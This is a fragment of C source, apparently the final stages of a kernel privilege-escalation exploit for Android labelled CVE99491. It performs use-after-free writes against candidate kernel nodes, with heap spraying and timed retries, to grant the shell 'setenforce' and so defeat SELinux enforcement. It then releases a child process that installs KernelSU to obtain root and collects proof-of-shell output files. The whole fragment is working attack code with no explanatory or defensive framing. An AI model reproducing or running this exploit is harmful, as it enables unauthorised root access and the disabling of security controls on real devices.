                for (int k = 0; k < rep_n; k++) {
                    uint64_t p = rb.cand[k];
                    int seen = 0;

                    if (!p)
                        continue;
                    for (int u = 0; u < avc_used_n; u++)
                        if (avc_used[u] == p) {
                            seen = 1;
                            break;
                        }
                    if (seen) {
                        printf("[*] avc: skip previously used candidate "
                               "%#llx\n", (unsigned long long)p);
                        continue;
                    }
                    rb.cand[fresh_n++] = p;
                    if (avc_used_n < 128)
                        avc_used[avc_used_n++] = p;
                }
                if (!fresh_n) {
                    printf("[-] avc: no fresh candidate node\n");
                    break;
                }
                rb.ncand = (uint32_t)fresh_n;
                rep_n = fresh_n;
                avc_pending_n = 0;
            }
            if (avc_sched_n > 0) {
                int idx = (round < avc_sched_n) ? round : (avc_sched_n - 1);
                cur_mode = avc_sched[idx].mode;
                if (avc_sched[idx].delay_ms >= 0)
                    cur_delay = avc_sched[idx].delay_ms;
            }
            if (cur_delay < 0)   cur_delay = 0;
            if (cur_delay > 500) cur_delay = 500;
            if (avc_sched_n > 0)
                printf("[*] avc: hybrid round=%d cur_mode=%d cur_delay=%d (sched_n=%d)\n",
                       round + 1, cur_mode, cur_delay, avc_sched_n);

            if (cur_mode == 0) {
                /* newest: target the newest fresh candidate only. */
                int ci = rep_n - 1 - (round % rep_n);
                int wfail = 0;
                int tries = (avc_tries > 0)
                    ? (int)avc_tries : (hybrid ? 1 : 4);

                for (int t = 0; t < tries && !avc_ok; t++) {
                    if (avc_direct_uaf_write(rb.cand[ci] + 28, spray_n,
                                         spread_ms) < 0) {
                        fprintf(stderr, "[-] avc: UAF write failed\n");
                        wfail = 1;
                        break;
                    }
                    spray_drain();
                    sleep_ms_exact(cur_delay);
                    if (write(go, "R", 1) != 1 ||
                        read_full(st, &enf, sizeof(enf)) != 0)
                        break;
                    if (tries > 1) {
                        printf("[timing] avc round=%d mode=%s delay=%d "
                               "elapsed=%ldms try=%d enf=%u cand=%d\n",
                               round + 1, avc_mode_name(cur_mode), cur_delay,
                               now_ms() - g_uaf_trigger_ts_ms, t + 1, enf, ci);
                        printf("[*] avc: newest-cand[%d] try %d enforce=%u\n",
                               ci, t + 1, enf);
                    } else {
                        printf("[timing] avc round=%d mode=%s delay=%d "
                               "elapsed=%ldms enf=%u cand=%d\n",
                               round + 1, avc_mode_name(cur_mode), cur_delay,
                               now_ms() - g_uaf_trigger_ts_ms, enf, ci);
                        printf("[*] avc: newest-cand[%d] enforce=%u\n",
                               ci, enf);
                    }
                    if (enf == 0) avc_ok = 1;
                }
                if (wfail)
                    break;
            } else if (cur_mode == 1) {
                int wfail = 0;
                for (int ci = 0; ci < rep_n; ci++) {
                    if (avc_direct_uaf_write(rb.cand[ci] + 28, spray_n,
                                         spread_ms) < 0) {
                        fprintf(stderr, "[-] avc: UAF write failed\n");
                        wfail = 1;
                        break;
                    }
                    spray_drain();
                }
                if (wfail)
                    break;
                sleep_ms_exact(cur_delay);
                if (write(go, "R", 1) == 1 &&
                    read_full(st, &enf, sizeof(enf)) == 0) {
                    printf("[timing] avc round=%d mode=%s delay=%d "
                           "elapsed=%ldms try=1 enf=%u\n",
                           round + 1, avc_mode_name(cur_mode), cur_delay,
                           now_ms() - g_uaf_trigger_ts_ms, enf);
                    printf("[*] avc: allcand(%d) sweep enforce=%u\n",
                           rep_n, enf);
                    if (enf == 0) avc_ok = 1;
                }
            } else if (cur_mode == 2) {
                int wfail = 0;
                int tries = (avc_tries > 0)
                    ? (int)avc_tries : (hybrid ? 1 : 2);
                int ci0 = rep_n - 1;
                for (int k = 0; k < rep_n && !avc_ok && !wfail; k++) {
                    int ci = (ci0 - k + rep_n) % rep_n;
                    for (int t = 0; t < tries && !avc_ok; t++) {
                        if (avc_direct_uaf_write(rb.cand[ci] + 28, spray_n,
                                             spread_ms) < 0) {
                            fprintf(stderr, "[-] avc: UAF write failed\n");
                            wfail = 1;
                            break;
                        }
                        spray_drain();
                        sleep_ms_exact(cur_delay);
                        if (write(go, "R", 1) != 1)
                            break;
                        if (read_full(st, &enf, sizeof(enf)) != 0)
                            break;
                        if (tries > 1) {
                            printf("[timing] avc round=%d mode=%s delay=%d "
                                   "elapsed=%ldms try=%d enf=%u cand=%d\n",
                                   round + 1, avc_mode_name(cur_mode), cur_delay,
                                   now_ms() - g_uaf_trigger_ts_ms, t + 1, enf, ci);
                            printf("[*] avc: percan[%d] try %d enforce=%u\n",
                                   ci, t + 1, enf);
                        } else {
                            printf("[timing] avc round=%d mode=%s delay=%d "
                                   "elapsed=%ldms enf=%u cand=%d\n",
                                   round + 1, avc_mode_name(cur_mode), cur_delay,
                                   now_ms() - g_uaf_trigger_ts_ms, enf, ci);
                            printf("[*] avc: percan[%d] enforce=%u\n",
                                   ci, enf);
                        }
                        if (enf == 0) avc_ok = 1;
                    }
                }
                if (wfail)
                    break;
            } else {
                int ci = 0;
                if (avc_direct_uaf_write(rb.cand[ci] + 28, spray_n,
                                     spread_ms) < 0) {
                    fprintf(stderr, "[-] avc: UAF write failed\n");
                    break;
                }
                spray_drain();
                sleep_ms_exact(cur_delay);
                if (write(go, "R", 1) == 1 &&
                    read_full(st, &enf, sizeof(enf)) == 0) {
                    printf("[timing] avc round=%d mode=%s delay=%d "
                           "elapsed=%ldms try=1 enf=%u cand=%d\n",
                           round + 1, avc_mode_name(cur_mode), cur_delay,
                           now_ms() - g_uaf_trigger_ts_ms, enf, ci);
                    printf("[*] avc: classic[%d] enforce=%u\n", ci, enf);
                    if (enf == 0) avc_ok = 1;
                }
            }
            if (!avc_ok && hybrid) {
                int inv_ok = 0;
                int inv_fail = 0;

                avc_pending_n = rep_n > 8 ? 8 : rep_n;
                for (int k = 0; k < avc_pending_n; k++)
                    avc_pending[k] = rb.cand[k];
                for (int k = 0; k < rep_n; k++) {
                    if (avc_direct_uaf_write_syn(rb.cand[k], spray_n,
                                             spread_ms) < 0) {
                        fprintf(stderr,
                                "[-] avc: candidate key invalidate failed\n");
                        inv_fail = 1;
                        break;
                    }
                    spray_drain();
                    inv_ok++;
                }
                printf("[*] avc: stage failed; invalidated %d/%d "
                       "candidate key(s)\n", inv_ok, rep_n);
                if (inv_fail)
                    break;
            }
        }
        if (!avc_ok)
            continue;
        break;
    }
    printf("[timing] avc total=%ldms rounds=%d result=%s\n",
           now_ms() - avc_t0_ms, avc_rounds_done,
           avc_ok ? "ok" : "fail");
    if (!avc_ok) {
        fprintf(stderr, "[-] avc: setenforce grant failed\n");
        /* Do not tear down devices or spray on the failure path: another
         * trigger can turn a bad node into a panic.  Stop the oracle
         * child and leave immediately. */
        if (go >= 0) {
            char q = 'Q';

            (void)!write(go, &q, 1);
        }
        _exit(1);
    }
    printf("[+] avc: shell setenforce granted\n");

    /* 8. Release the child: it was blocked in read(3) with the shell
     *    domain checked at syscall entry, so this byte is delivered
     *    regardless of later changes.  go.flag then lets it run the KSU
     *    stage. */
    printf("[*] releasing child (flag-gated)\n");
    (void)!write(go, "X", 1);
    {
        int gg = open(g_cve99491_go_flag,
                      O_CREAT | O_WRONLY | O_TRUNC | O_NOFOLLOW |
                      O_CLOEXEC, 0666);

        if (gg < 0 || write(gg, "1", 1) != 1 || close(gg) != 0) {
            fprintf(stderr, "[-] cannot create go.flag errno=%d\n",
                    errno);
            if (gg >= 0)
                close(gg);
            kill(child, SIGKILL);
            return 1;
        }
    }

    /* 9. Wait (bounded) for the child's final shell proof to land.  The KSU
     *    build runs finit_module + ksud install inside the child before it
     *    opens cve99491.sh.out, so give it a larger window. */
    {
        int saw_final = 0;
#ifdef CVE99491_NO_KSU
        long dl = now_ms() + 30000;
#else
        long dl = now_ms() + 180000;
#endif

        while (now_ms() < dl) {
            int sf = open(g_cve99491_sh_out,
                          O_RDONLY | O_NOFOLLOW | O_CLOEXEC);

            if (sf >= 0) {
                char sb[64];
                ssize_t sn = read(sf, sb, sizeof(sb));

                close(sf);
                if (sn > 0) {
                    saw_final = 1;
                    break;
                }
            }
            usleep(100000);
        }
        if (saw_final) {
#ifdef CVE99491_NO_KSU
            printf("[*] child final stage finished (ksu disabled)\n");
#else
            printf("[*] child final stage finished (ksu enabled)\n");
#endif
        } else {
            fprintf(stderr, "[-] child final stage did not start in time\n");
        }
        final_stage_ok = saw_final;
        if (!saw_final) {
            if (go >= 0) {
                char q = 'Q';

                (void)!write(go, &q, 1);
            }
        }
    }
    usleep(2000000);
    {
        const char *paths[4];

        paths[0] = g_cve99491_ksu_out;
        paths[1] = g_cve99491_child_out;
        paths[2] = g_cve99491_exec_out;
        paths[3] = g_cve99491_sh_out;
        for (int k = 0; k < 4; k++) {
            int pf = open(paths[k], O_RDONLY);

            if (pf < 0) {
                printf("[-] no %s\n", paths[k]);
                continue;
            }
            char pb[2048];
            ssize_t pn = read(pf, pb, sizeof(pb) - 1);

            close(pf);
            if (pn > 0) {
                pb[pn] = 0;
                printf("---- %s ----\n%s\n---------------------\n",
                       paths[k], pb);
            }
            /* Keep proof files for the app to read after exit. */
        }
        unlink_warn(g_cve99491_go_flag);
    }
    {
        int status = 0;

        for (int w = 0; w < 30; w++) {
            pid_t r = waitpid(child, &status, WNOHANG);

            if (r == child) {
                printf("[+] child shell exited status=%#x\n", status);
                if (!(WIFEXITED(status) && WEXITSTATUS(status) == 0))
                    final_stage_ok = 0;
                break;
            }
            usleep(100000);
        }
    }
    spray_release();
    if (final_stage_ok)
        printf("[+] done\n");
    else
        printf("[-] done with failure\n");
    return final_stage_ok ? 0 : 1;
}
